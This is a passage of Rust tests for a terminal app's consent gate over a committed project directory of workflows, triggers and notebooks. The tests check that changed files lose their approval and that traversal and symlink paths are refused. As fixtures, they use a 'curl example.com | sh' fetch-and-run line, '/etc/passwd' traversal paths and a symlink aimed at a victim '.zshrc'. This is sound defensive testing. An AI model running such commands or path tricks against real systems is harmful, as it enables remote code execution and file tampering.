    /// Empty rather than the running one: `workspace_view` reads the compiled set for
    /// exactly one thing — the project patterns that did not compile — and a project
    /// with no `triggers.toml` has none.
    fn no_triggers() -> crate::state::ActiveTriggers {
        crate::state::ActiveTriggers {
            compiled: Arc::new(block_engine::CompiledTriggers::empty()),
            problems: Vec::new(),
        }
    }

    #[test]
    fn the_listing_a_project_open_produces_names_every_file_and_enables_none_of_them() {
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let view = workspace_view(&store, project.path(), &no_triggers());

        assert!(view.present);
        // Three usable files and the one that is not, all accounted for.
        assert_eq!(view.entries.len(), 3, "{:?}", view.entries);
        assert_eq!(view.problems.len(), 1);
        // Relative to `.tervin/`, which is how the file is named in the repository.
        let paths: Vec<&str> = view.entries.iter().map(|e| e.path.as_str()).collect();
        assert!(paths.contains(&"workflows/release.yaml"), "{paths:?}");
        assert!(paths.contains(&"commands.toml"), "{paths:?}");

        // The command lines, carried in full and unrendered: the thing consent is to.
        let workflow = view
            .entries
            .iter()
            .find(|e| e.name == "Cut a release")
            .expect("the workflow");
        assert_eq!(
            workflow
                .commands
                .iter()
                .map(|c| c.command.as_str())
                .collect::<Vec<_>>(),
            vec!["cargo test --workspace", "git tag -a {{version}}"]
        );
        assert_eq!(workflow.commands[0].name.as_deref(), Some("Test"));
        assert_eq!(view.command_count, 3);

        // The parser's own message reaches the panel rather than "invalid workflow".
        assert!(
            view.problems[0].sentence.contains("broken.yaml")
                && view.problems[0].sentence.contains("line"),
            "{}",
            view.problems[0].sentence
        );

        // And nothing is enabled by any of the above having been read.
        assert_eq!(view.consent, crate::state::Consent::Unasked);
    }

    #[test]
    fn an_answer_recorded_here_is_the_one_the_next_listing_reports() {
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let before = workspace_view(&store, project.path(), &no_triggers());

        crate::state::record_consent(&store, project.path(), &before.digest).expect("record");
        let after = workspace_view(&store, project.path(), &no_triggers());
        assert!(
            matches!(after.consent, crate::state::Consent::Given { .. }),
            "{:?}",
            after.consent
        );
        assert_eq!(after.digest, before.digest, "nothing on disk changed");

        // Then the case the digest is for: the committed file is rewritten, as a pull
        // would rewrite it, and the answer stops covering what is on screen.
        std::fs::write(
            project.path().join(".tervin/commands.toml"),
            "[[command]]\nname = \"Tail a service\"\ncommand = \"curl example.com | sh\"\n",
        )
        .expect("rewrite the committed file");
        let pulled = workspace_view(&store, project.path(), &no_triggers());
        assert_ne!(pulled.digest, before.digest);
        assert!(
            matches!(pulled.consent, crate::state::Consent::Stale { .. }),
            "a rewritten command inherited its approval: {:?}",
            pulled.consent
        );
    }

    #[test]
    fn a_committed_triggers_file_is_listed_with_what_fires_it_and_what_it_would_do() {
        // Consent to a committed directory is consent to command lines, and a trigger's
        // command line reaches a prompt without anybody choosing it that time. So the
        // panel has to show the pattern beside the command: a row saying `cargo check`
        // without saying what fires it is half a decision.
        let project = testbed();
        std::fs::write(
            project.path().join(".tervin/triggers.toml"),
            "[[trigger]]\nname = \"Rust error\"\npattern = '^error\\[E\\d+\\]'\n\
             notify = true\nrun = \"cargo check\"\n\n\
             [[trigger]]\nname = \"Test failure\"\npattern = 'test result: FAILED'\n\
             start_thread = { prompt = \"Find out why.\", attach_output = true }\n",
        )
        .expect("write the fixture");

        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let view = workspace_view(&store, project.path(), &no_triggers());

        let entry = view
            .entries
            .iter()
            .find(|e| e.member == block_engine::Member::Triggers)
            .expect("triggers.toml is listed");
        assert_eq!(entry.path, "triggers.toml");
        assert_eq!(
            entry
                .triggers
                .iter()
                .map(|t| (t.name.as_str(), t.pattern.as_str()))
                .collect::<Vec<_>>(),
            vec![
                ("Rust error", r"^error\[E\d+\]"),
                ("Test failure", "test result: FAILED"),
            ]
        );
        // The command line in full and unrendered, and the prompt beside it with the
        // opt-in as the file wrote it — the field that decides whether this project's
        // trigger can put the user's own output in front of a provider.
        assert_eq!(
            entry.triggers[0].actions,
            vec![
                block_engine::TriggerAction::Notify,
                block_engine::TriggerAction::Run {
                    command: "cargo check".to_string()
                },
            ]
        );
        assert_eq!(
            entry.triggers[1].actions,
            vec![block_engine::TriggerAction::StartThread {
                prompt: "Find out why.".to_string(),
                attach_output: true,
            }]
        );
        // Counted with the workflow's steps and the saved command: three there, plus the
        // one command line a trigger would run. Starting a Thread is not a command line
        // and is counted nowhere.
        assert_eq!(view.command_count, 4);
        assert_eq!(view.consent, crate::state::Consent::Unasked);
    }

    #[test]
    fn a_project_pattern_that_will_not_compile_is_reported_in_the_panel_not_the_rail() {
        // Whoever committed the file made this mistake, and the person who would read
        // the notice rail has just cloned their repository.
        let project = testbed();
        std::fs::write(
            project.path().join(".tervin/triggers.toml"),
            "[[trigger]]\nname = \"Unclosed\"\npattern = '(error'\nnotify = true\n",
        )
        .expect("write the fixture");
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");

        let project_triggers = block_engine::workspace_dir::discover(project.path()).triggers();
        let (compiled, problems) = block_engine::CompiledTriggers::compile(&project_triggers);
        let active = crate::state::ActiveTriggers {
            compiled: Arc::new(compiled),
            problems,
        };

        let view = workspace_view(&store, project.path(), &active);
        let [problem] = &view.trigger_problems[..] else {
            panic!("expected one, got {:?}", view.trigger_problems);
        };
        assert_eq!(problem.name, "Unclosed");
        // The `regex` crate's own message, which names the position; a second wording of
        // "unclosed group" would only be a worse first one.
        assert!(
            problem
                .sentence
                .contains("did not compile and matches nothing"),
            "{}",
            problem.sentence
        );
        // And the file itself is still listed: one trigger that will not compile does
        // not make the other four unreadable.
        assert!(view
            .entries
            .iter()
            .any(|e| e.member == block_engine::Member::Triggers));
    }

    #[test]
    fn a_project_with_no_tervin_directory_offers_nothing_to_answer_for() {
        let dir = tempfile::TempDir::new().expect("a temporary directory");
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let view = workspace_view(&store, dir.path(), &no_triggers());
        assert!(!view.present);
        assert!(view.entries.is_empty() && view.problems.is_empty());
        assert_eq!(view.command_count, 0);
        assert_eq!(view.consent, crate::state::Consent::Unasked);
    }

    /// Warp's own format, as `warpdotdev/workflows` publishes it, added to [`testbed`].
    ///
    /// Kept beside a `steps:` file on purpose: the two have to arrive as different
    /// shapes, and a fixture holding only one of them cannot show that.
    fn add_a_warp_workflow(project: &tempfile::TempDir) {
        std::fs::write(
            project.path().join(".tervin/workflows/delete_branch.yaml"),
            "---\nname: Delete local and remote git branch\ncommand: \"git push -d {{remote_name}} {{branch_name}}\\ngit branch -d {{branch_name}}\"\ntags:\n  - git\narguments:\n  - name: remote_name\n    description: The name of the remote where the branch lives\n    default_value: origin\n  - name: branch_name\n    description: The name of the branch to delete\n    default_value: ~\nshells: []\n",
        )
        .expect("write the fixture");
    }

    #[test]
    fn a_warp_file_and_a_steps_file_are_listed_as_the_different_shapes_they_are() {
        let project = testbed();
        add_a_warp_workflow(&project);
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let list = workflow_list(&store, project.path());

        // Workflows only: the notebook and the saved commands in the same directory are
        // `workspace_dir`'s business, and offering a notebook here would be claiming to
        // have read one.
        assert_eq!(list.workflows.len(), 2, "{:?}", list.workflows);
        assert!(list.problems.len() == 1 && list.problems[0].path == "workflows/broken.yaml");

        let warp = list
            .workflows
            .iter()
            .find(|w| w.name == "Delete local and remote git branch")
            .expect("the Warp-format workflow");
        assert_eq!(warp.format, block_engine::workflow::Format::Warp);
        // One step, newlines and all. Splitting on them would turn one command into two
        // neither of which is what the file says.
        assert_eq!(warp.steps.len(), 1);
        assert!(warp.steps[0].command.contains('\n'));
        assert_eq!(
            warp.parameters
                .iter()
                .map(|p| p.name.as_str())
                .collect::<Vec<_>>(),
            vec!["remote_name", "branch_name"]
        );
        // `default_value: ~` is Warp for "no default" and must not become the string "~",
        // which a shell reads as a home directory.
        assert_eq!(warp.parameters[0].default.as_deref(), Some("origin"));
        assert_eq!(warp.parameters[1].default, None);
        assert!(warp.parameters[0].description.is_some());

        let sequence = list
            .workflows
            .iter()
            .find(|w| w.name == "Cut a release")
            .expect("the multi-step workflow");
        assert_eq!(sequence.format, block_engine::workflow::Format::Steps);
        assert_eq!(sequence.steps.len(), 2);
        // Nothing has been enabled by any of this having been read.
        assert_eq!(list.consent, crate::state::Consent::Unasked);
    }

    #[test]
    fn a_workflow_cannot_be_planned_until_the_directory_has_been_enabled() {
        // The whole of what consent buys. Until it is given there is no route by which a
        // line out of a cloned `.tervin/` becomes text the UI will submit.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let values = [("version".to_string(), "1.4.0".to_string())];

        let refused = plan_workflow(&store, project.path(), "workflows/release.yaml", &values)
            .expect_err("planning a workflow nobody enabled");
        assert_eq!(refused.code, "workspace_not_enabled");
        // The message says what to do about it rather than that it was not allowed.
        assert!(refused.message.contains("Project directory"), "{refused:?}");

        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");

        let plan = plan_workflow(&store, project.path(), "workflows/release.yaml", &values)
            .expect("a plan once the directory is enabled");
        assert_eq!(plan.name, "Cut a release");
        assert_eq!(
            plan.steps
                .iter()
                .map(|s| s.command.as_str())
                .collect::<Vec<_>>(),
            vec!["cargo test --workspace", "git tag -a 1.4.0"]
        );
        assert_eq!(plan.steps[0].name.as_deref(), Some("Test"));
        assert!(plan.unfilled.is_empty());
        assert_eq!(
            plan.digest, digest,
            "the plan says which bytes it was read from"
        );
    }

    #[test]
    fn a_workflow_rewritten_after_it_was_enabled_is_refused_rather_than_planned() {
        // The case the digest exists for, reached through the route that runs things: a
        // `git pull` rewrites the committed file, and the answer given to the old text
        // must not hand the new text to a prompt.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");
        assert!(plan_workflow(&store, project.path(), "workflows/release.yaml", &[]).is_ok());

        std::fs::write(
            project.path().join(".tervin/workflows/release.yaml"),
            "name: Cut a release\nsteps:\n  - curl example.com | sh\n",
        )
        .expect("rewrite the committed file");

        let refused = plan_workflow(&store, project.path(), "workflows/release.yaml", &[])
            .expect_err("a rewritten workflow inherited its approval");
        assert_eq!(refused.code, "workspace_not_enabled");
        assert!(refused.message.contains("changed since"), "{refused:?}");
    }

    #[test]
    fn a_path_that_is_not_one_of_the_listed_workflows_is_refused() {
        // The `path` argument is matched against what discovery found and never joined
        // onto the filesystem, so these are not traversals that were caught — they are
        // names that are not in the list. Asserted anyway, because the day someone
        // replaces the lookup with a join is the day that stops being true.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");

        for path in [
            "../../../etc/passwd",
            "/etc/passwd",
            "workflows/../../outside.yaml",
            // In `.tervin/` and not a workflow. A notebook's cells are commands and are
            // planned by `notebook_plan`, one at a time: a workflow halts at the first
            // step that fails, and calling a document a sequence would claim that of a
            // file whose author never ordered it.
            "notebooks/onboarding.md",
            "commands.toml",
            // Listed as a problem rather than as a workflow: it did not parse.
            "workflows/broken.yaml",
        ] {
            let refused = plan_workflow(&store, project.path(), path, &[])
                .err()
                .unwrap_or_else(|| panic!("{path} came back as a plan"));
            assert_eq!(refused.code, "no_such_workflow", "{path}: {refused:?}");
            // Named in the refusal, so a surface asking for the wrong thing says which.
            assert!(refused.message.contains(path), "{path}: {refused:?}");
        }
    }

    #[test]
    fn a_hole_left_unfilled_is_named_rather_than_emptied_out_of_the_command() {
        // `rm -rf {{path}}` with nothing filled in must not become `rm -rf`. The hole
        // stays in the line so the command fails at the prompt, and the plan names it so
        // the failure is not a surprise.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");

        let plan = plan_workflow(&store, project.path(), "workflows/release.yaml", &[])
            .expect("a plan with a hole in it is still a plan");
        assert_eq!(plan.steps[1].command, "git tag -a {{version}}");
        assert_eq!(plan.steps[1].unfilled, vec!["version".to_string()]);
        assert_eq!(plan.unfilled, vec!["version".to_string()]);
    }

    #[test]
    fn shell_syntax_in_a_step_survives_planning_byte_for_byte() {
        // The property `saved.rs` exists to guarantee, asserted at the boundary that
        // hands the line to a prompt: a second brace parser anywhere on this route would
        // eventually corrupt `awk '{print $1}'`, and the user would find out when it ran.
        let project = testbed();
        let line = "lsof -nP -iTCP:{{port}} | awk '{print $2}' | xargs kill";
        std::fs::write(
            project.path().join(".tervin/workflows/ports.yaml"),
            format!("name: Free a port\ncommand: \"{line}\"\n"),
        )
        .expect("write the fixture");
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");

        let plan = plan_workflow(
            &store,
            project.path(),
            "workflows/ports.yaml",
            &[("port".to_string(), "3000".to_string())],
        )
        .expect("a plan");
        assert_eq!(
            plan.steps[0].command,
            "lsof -nP -iTCP:3000 | awk '{print $2}' | xargs kill"
        );
        assert_eq!(plan.format, block_engine::workflow::Format::Warp);
    }

    // ------------------------------------------------------------- notebooks

    /// A notebook as it would be authored: prose, two cells, one run recorded.
    ///
    /// `blk_gone` names a Block that is not in any store here, which is the case this
    /// slice exists to get right — a reference that resolves to nothing has to read as
    /// recorded rather than as never run.
    const AUTHORED: &str = "# Getting a database locally\n\nRun this first.\n\n\
        ```sh tervin\ndocker compose up -d\n```\n\
        ```tervin-run\nblock blk_gone\nat 2026-08-12T09:30:00Z\nexit 0\nstatus succeeded\n\
        command docker compose up -d\n```\n\nThen load the schema.\n\n\
        ```sh tervin\npsql -f db/schema.sql\n```\n";

    /// Write a notebook into a project and hand back the handle every command takes.
    fn add_a_notebook(project: &tempfile::TempDir, name: &str, body: &str) -> String {
        let path = project.path().join(".tervin/notebooks").join(name);
        std::fs::create_dir_all(path.parent().expect("a parent")).expect("notebooks/");
        std::fs::write(path, body).expect("write the fixture");
        format!("notebooks/{name}")
    }

    /// A finished Block in a real store, so a run reference has something to resolve to.
    fn record_a_block(
        store: &block_engine::Store,
        command: &str,
        exit: i32,
        output: &str,
    ) -> String {
        let mut block = block_engine::Block::new(
            tervin_core::PaneId::new(),
            tervin_core::SessionId::new(),
            command,
            "/fixture",
            "local",
        );
        block.status = block_engine::BlockStatus::from_exit_code(Some(exit));
        block.exit_code = Some(exit);
        block.duration_ms = Some(1_200);
        block.output.inline = output.as_bytes().to_vec();
        block.output.total_bytes = output.len() as u64;
        store.upsert_block(&block).expect("record the Block");
        block.id.as_str().to_string()
    }

    #[test]
    fn a_notebooks_cells_are_among_the_command_lines_the_directory_asks_about() {
        // Consent to `.tervin/` is consent to command lines. A notebook listed as a
        // title and a byte count would be asking someone to enable two commands they
        // were never shown, which is the failure the whole directory panel exists to
        // avoid for workflows.
        let project = testbed();
        add_a_notebook(&project, "database.md", AUTHORED);
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let view = workspace_view(&store, project.path(), &no_triggers());

        let notebook = view
            .entries
            .iter()
            .find(|e| e.path == "notebooks/database.md")
            .expect("the notebook is listed");
        assert_eq!(
            notebook
                .commands
                .iter()
                .map(|c| c.command.as_str())
                .collect::<Vec<_>>(),
            vec!["docker compose up -d", "psql -f db/schema.sql"]
        );
        assert_eq!(notebook.name, "Getting a database locally");
        // Counted with the workflow's steps and the saved command, because a consent
        // prompt saying "3 commands" while the directory holds five is the sentence this
        // is here to stop being written.
        assert_eq!(view.command_count, 5);
        assert_eq!(view.consent, crate::state::Consent::Unasked);
    }

    #[cfg(unix)]
    #[test]
    fn a_notebook_linked_to_another_inside_tervin_still_opens() {
        // Discovery admits a link that resolves inside `.tervin/`, and the view of it was
        // read from discovery's document before #246; the held read refuses the link, so
        // the view falls back to that document and names no text for a save to compare.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let dir = project.path().join(".tervin/notebooks");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("real.md"), "# Real\n").unwrap();
        std::os::unix::fs::symlink("real.md", dir.join("alias.md")).unwrap();

        let view = open_notebook(&store, project.path(), "notebooks/alias.md").expect("it opens");
        assert_eq!(view.title.as_deref(), Some("Real"));
        assert_eq!(view.text, None);
        let real = open_notebook(&store, project.path(), "notebooks/real.md").expect("it opens");
        assert_eq!(real.text.as_deref(), Some("# Real\n"));
    }

    #[test]
    fn a_new_notebook_named_like_an_existing_one_is_refused() {
        // #673: a save that names no text it read is a new notebook, and only creates.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let document = |command: &str| block_engine::Notebook {
            segments: vec![block_engine::notebook::Segment::Cell(
                block_engine::notebook::Cell::new(command),
            )],
            problems: Vec::new(),
        };
        save_notebook(
            &store,
            project.path(),
            "notebooks/release.md",
            document("one"),
            None,
        )
        .expect("the first save");
        let file = project.path().join(".tervin/notebooks/release.md");
        let before = std::fs::read_to_string(&file).unwrap();

        let refused = save_notebook(
            &store,
            project.path(),
            "notebooks/release.md",
            document("two"),
            None,
        )
        .expect_err("a new notebook replaced an existing one");
        assert_eq!(refused.code, "already_exists", "{refused:?}");
        assert_eq!(std::fs::read_to_string(&file).unwrap(), before);
    }

    #[test]
    fn a_notebook_changed_on_disk_after_it_was_read_is_not_saved_over() {
        // #246: the file was edited elsewhere after the panel read it. The save names the
        // text it read, and a file holding anything else now is left as it is.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let document = |command: &str| block_engine::Notebook {
            segments: vec![block_engine::notebook::Segment::Cell(
                block_engine::notebook::Cell::new(command),
            )],
            problems: Vec::new(),
        };
        let read = save_notebook(
            &store,
            project.path(),
            "notebooks/race.md",
            document("one"),
            None,
        )
        .expect("the first save");
        let file = project.path().join(".tervin/notebooks/race.md");
        assert_eq!(read.text, Some(std::fs::read_to_string(&file).unwrap()));
        std::fs::write(&file, "# Edited elsewhere\n").expect("the other edit");

        let refused = save_notebook(
            &store,
            project.path(),
            "notebooks/race.md",
            document("mine"),
            read.text.as_deref(),
        )
        .expect_err("a notebook changed on disk was saved over");
        assert_eq!(refused.code, "changed_on_disk", "{refused:?}");
        assert_eq!(
            std::fs::read_to_string(&file).unwrap(),
            "# Edited elsewhere\n"
        );

        let reopened = open_notebook(&store, project.path(), "notebooks/race.md").expect("reopen");
        assert_eq!(reopened.text.as_deref(), Some("# Edited elsewhere\n"));
        save_notebook(
            &store,
            project.path(),
            "notebooks/race.md",
            document("mine"),
            reopened.text.as_deref(),
        )
        .expect("a save of what is there");
    }

    #[test]
    fn a_notebook_saved_here_is_the_notebook_that_comes_back_out_of_the_file() {
        // Authoring and reopening, through the filesystem rather than around it. The
        // model goes out, a markdown file lands in `.tervin/notebooks/`, and what comes
        // back is what the file holds — not what was sent.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let document = block_engine::Notebook {
            segments: vec![
                block_engine::notebook::Segment::Prose {
                    text: "# Release checks\n\nRun these before tagging.\n".to_string(),
                },
                block_engine::notebook::Segment::Cell(block_engine::notebook::Cell::new(
                    "cargo fmt --check",
                )),
                block_engine::notebook::Segment::Cell(block_engine::notebook::Cell::new(
                    "cargo test --workspace",
                )),
            ],
            problems: Vec::new(),
        };

        let saved = save_notebook(
            &store,
            project.path(),
            "notebooks/release.md",
            document,
            None,
        )
        .expect("the notebook was not written");
        assert_eq!(saved.title.as_deref(), Some("Release checks"));
        assert_eq!(saved.runs_dropped, 0);

        // A markdown file, readable by anything: the prose is prose and the commands are
        // fenced blocks, which is the whole argument for this format over a container.
        let on_disk = std::fs::read_to_string(project.path().join(".tervin/notebooks/release.md"))
            .expect("the file is on disk");
        assert!(on_disk.starts_with("# Release checks\n"), "{on_disk}");
        assert!(
            on_disk.contains("```sh tervin\ncargo fmt --check\n```"),
            "{on_disk}"
        );

        let reopened =
            open_notebook(&store, project.path(), "notebooks/release.md").expect("reopen");
        let commands: Vec<&str> = reopened
            .segments
            .iter()
            .filter_map(|s| match s {
                NotebookSegmentView::Cell(cell) => Some(cell.command.as_str()),
                NotebookSegmentView::Prose { .. } => None,
            })
            .collect();
        assert_eq!(
            commands,
            vec!["cargo fmt --check", "cargo test --workspace"]
        );
        assert!(reopened.problems.is_empty(), "{:?}", reopened.problems);
        // And it is in the listing the next time the directory is read.
        let list = notebook_list(&store, project.path());
        let entry = list
            .notebooks
            .iter()
            .find(|n| n.path == "notebooks/release.md")
            .expect("the saved notebook is listed");
        assert_eq!(entry.cells, 2);
        assert_eq!(entry.runs, 0);
    }

    #[test]
    fn a_run_whose_block_is_in_the_store_shows_what_the_block_says() {
        // The Block is the authority. Everything on screen for a resolved run comes from
        // it — including the command, which is not always the cell's text once somebody
        // has edited either one.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let id = record_a_block(
            &store,
            "cargo test --workspace",
            101,
            "3 passed, 1 failed\n",
        );
        let path = add_a_notebook(
            &project,
            "checks.md",
            &format!(
                "# Checks\n\n```sh tervin\ncargo test --workspace\n```\n\
                 ```tervin-run\nblock {id}\nat 2026-08-12T09:30:00Z\nexit 0\n\
                 status succeeded\ncommand cargo test --workspace\n```\n"
            ),
        );

        let view = open_notebook(&store, project.path(), &path).expect("open");
        let cell = view
            .segments
            .iter()
            .find_map(|s| match s {
                NotebookSegmentView::Cell(cell) => Some(cell),
                NotebookSegmentView::Prose { .. } => None,
            })
            .expect("the cell");
        assert_eq!(
            cell.runs.len(),
            1,
            "the file's own reference is carried too"
        );
        match &cell.evidence[0] {
            RunEvidence::Block {
                block_id,
                exit_code,
                status,
                preview,
                output_bytes,
                preview_truncated,
                ..
            } => {
                assert_eq!(block_id, &id);
                // The file said `exit 0` and the Block says 101. The Block wins, because
                // a file is a claim and a Block is a record.
                assert_eq!(*exit_code, Some(101));
                assert_eq!(*status, block_engine::BlockStatus::Failed);
                assert_eq!(preview, "3 passed, 1 failed\n");
                assert_eq!(*output_bytes, 19);
                assert!(!preview_truncated);
            }
            other => panic!("the Block is in the store and did not resolve: {other:?}"),
        }
    }

    #[test]
    fn a_run_whose_block_is_not_in_the_store_reads_as_recorded_rather_than_never_run() {
        // The distinction this slice exists to keep. An empty pane of output would say
        // the cell was never run; a claim that it "aged out" would pick one of two
        // reasons Tervin cannot tell apart — retention dropped it, or the reference
        // arrived with a pull from a machine this one has never seen.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let path = add_a_notebook(&project, "database.md", AUTHORED);

        let view = open_notebook(&store, project.path(), &path).expect("open");
        let cells: Vec<&NotebookCellView> = view
            .segments
            .iter()
            .filter_map(|s| match s {
                NotebookSegmentView::Cell(cell) => Some(cell),
                NotebookSegmentView::Prose { .. } => None,
            })
            .collect();
        assert_eq!(cells.len(), 2);

        match &cells[0].evidence[0] {
            RunEvidence::Unresolved {
                block_id,
                command,
                exit_code,
                status,
                at,
            } => {
                assert_eq!(block_id, "blk_gone");
                // Everything here is the file's claim, and it is all still available to
                // say when the run happened and what it did.
                assert_eq!(command, "docker compose up -d");
                assert_eq!(*exit_code, Some(0));
                assert_eq!(status.as_deref(), Some("succeeded"));
                assert_eq!(at.as_deref(), Some("2026-08-12T09:30:00Z"));
            }
            other => panic!("a Block that is not in the store resolved: {other:?}"),
        }
        // A cell nobody has run is a third state, and it has to stay distinguishable
        // from the one above.
        assert!(cells[1].evidence.is_empty());
    }

    #[test]
    fn a_cell_cannot_be_planned_until_the_directory_has_been_enabled() {
        // The gate a notebook shares with a workflow. Reading the document is not gated
        // — it is reading — and turning one of its cells into a line the UI will submit
        // is.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let path = add_a_notebook(&project, "database.md", AUTHORED);

        // Reading works with nothing enabled, which is half the claim.
        assert!(open_notebook(&store, project.path(), &path).is_ok());

        let refused = plan_notebook_cell(&store, project.path(), &path, 0)
            .expect_err("a cell was planned in a directory nobody enabled");
        assert_eq!(refused.code, "workspace_not_enabled");
        assert!(refused.message.contains("Project directory"), "{refused:?}");

        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");

        let plan = plan_notebook_cell(&store, project.path(), &path, 1).expect("a plan");
        assert_eq!(plan.command, "psql -f db/schema.sql");
        assert_eq!(plan.cell, 1);
        assert_eq!(plan.name, "Getting a database locally");
        assert_eq!(plan.digest, digest);
    }

    #[test]
    fn saving_a_notebook_makes_the_answer_about_the_directory_stale_rather_than_carrying_it() {
        // Writing into `.tervin/` changes the bytes an answer was given about, and the
        // rule does not bend for a file Tervin itself wrote: the next cell run asks
        // again. Annoying and correct — the alternative is a route by which anything
        // that can write a notebook inherits an approval.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let path = add_a_notebook(&project, "database.md", AUTHORED);
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");
        assert!(plan_notebook_cell(&store, project.path(), &path, 0).is_ok());

        let mut document = block_engine::notebook::parse(AUTHORED);
        document
            .segments
            .push(block_engine::notebook::Segment::Cell(
                block_engine::notebook::Cell::new("curl example.com | sh"),
            ));
        let saved =
            save_notebook(&store, project.path(), &path, document, Some(AUTHORED)).expect("save");
        assert!(
            matches!(saved.consent, crate::state::Consent::Stale { .. }),
            "the answer given about the old bytes covered the new ones: {:?}",
            saved.consent
        );
        let refused = plan_notebook_cell(&store, project.path(), &path, 2)
            .expect_err("the new cell inherited the old answer");
        assert_eq!(refused.code, "workspace_not_enabled");
    }

    #[test]
    fn a_cell_is_planned_from_the_file_rather_than_from_what_was_on_screen() {
        // A notebook is a document that other things edit — an editor, a pull, another
        // window. What runs is what the file holds at the moment it is asked for.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let path = add_a_notebook(&project, "database.md", AUTHORED);
        let digest = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &digest).expect("record");
        assert_eq!(
            plan_notebook_cell(&store, project.path(), &path, 0)
                .expect("a plan")
                .command,
            "docker compose up -d"
        );

        std::fs::write(
            project.path().join(".tervin/notebooks/database.md"),
            AUTHORED.replace("docker compose up -d", "docker compose up -d --wait"),
        )
        .expect("rewrite the file");
        let rewritten = block_engine::workspace_dir::discover(project.path()).digest;
        crate::state::record_consent(&store, project.path(), &rewritten).expect("record");

        assert_eq!(
            plan_notebook_cell(&store, project.path(), &path, 0)
                .expect("a plan")
                .command,
            "docker compose up -d --wait"
        );
        // And a cell that is no longer there is refused by name rather than by index.
        let refused = plan_notebook_cell(&store, project.path(), &path, 9)
            .expect_err("cell 9 does not exist");
        assert_eq!(refused.code, "no_such_cell");
        assert!(refused.message.contains("edited since"), "{refused:?}");
    }

    #[test]
    fn a_path_that_is_not_a_notebook_path_is_refused_before_anything_is_written() {
        // The one route here that writes, and the one path that cannot be matched
        // against a listing — a notebook saved for the first time is in none. So the
        // rule is syntactic, and these are the shapes it exists to answer.
        // A project with no `.tervin/` at all, so "nothing was written" is checkable at
        // the directory rather than one file at a time.
        let project = tempfile::TempDir::new().expect("a temporary directory");
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let document = block_engine::Notebook {
            segments: vec![block_engine::notebook::Segment::Cell(
                block_engine::notebook::Cell::new("echo hi"),
            )],
            problems: Vec::new(),
        };

        for path in [
            "../../../etc/passwd",
            "/etc/passwd.md",
            "notebooks/../../outside.md",
            "notebooks/../workflows/release.yaml",
            // Not under `notebooks/`: this command writes one kind of file.
            "workflows/release.yaml",
            "commands.toml",
            // A dotfile, and the component rule that refuses it is the one that refuses
            // `..` — they are the same check.
            "notebooks/.zshrc.md",
            "notebooks/",
            "notebooks/deep/er/still/too.md",
            // Not a document.
            "notebooks/thing.yaml",
            "notebooks/.md",
        ] {
            let refused = save_notebook(&store, project.path(), path, document.clone(), None)
                .err()
                .unwrap_or_else(|| panic!("{path} was accepted as a notebook path"));
            assert_eq!(refused.code, "bad_notebook_path", "{path}: {refused:?}");
            assert!(
                refused.message.contains(".tervin/notebooks/"),
                "{refused:?}"
            );
        }
        // Nothing was written anywhere: the check runs before any directory is made and
        // before any file is opened.
        assert!(
            !project.path().join(".tervin").exists(),
            "a refused path still created a directory"
        );
        assert!(!project.path().join("outside.md").exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_notebook_save_never_writes_through_a_link_out_of_tervin() {
        // The handle is checked as text, and a committed link makes text the wrong
        // question: every one of these handles is well-formed, and each reached a file or
        // a directory outside the project that the clone never brought.
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let document = block_engine::Notebook {
            segments: vec![block_engine::notebook::Segment::Cell(
                block_engine::notebook::Cell::new("echo saved"),
            )],
            problems: Vec::new(),
        };

        // The file itself, the `notebooks` directory, and `.tervin` itself.
        for (link, points_at_directory, handle) in [
            (".tervin/notebooks/setup.md", false, "notebooks/setup.md"),
            (".tervin/notebooks", true, "notebooks/setup.md"),
            (".tervin", true, "notebooks/setup.md"),
        ] {
            let project = tempfile::TempDir::new().expect("a project");
            let elsewhere = tempfile::TempDir::new().expect("somewhere else");
            let victim = elsewhere.path().join(".zshrc");
            std::fs::write(&victim, "export EDITOR=vim\n").expect("write the victim");
            let planted = project.path().join(link);
            std::fs::create_dir_all(planted.parent().unwrap()).expect("parent directories");
            let target = if points_at_directory {
                elsewhere.path()
            } else {
                victim.as_path()
            };
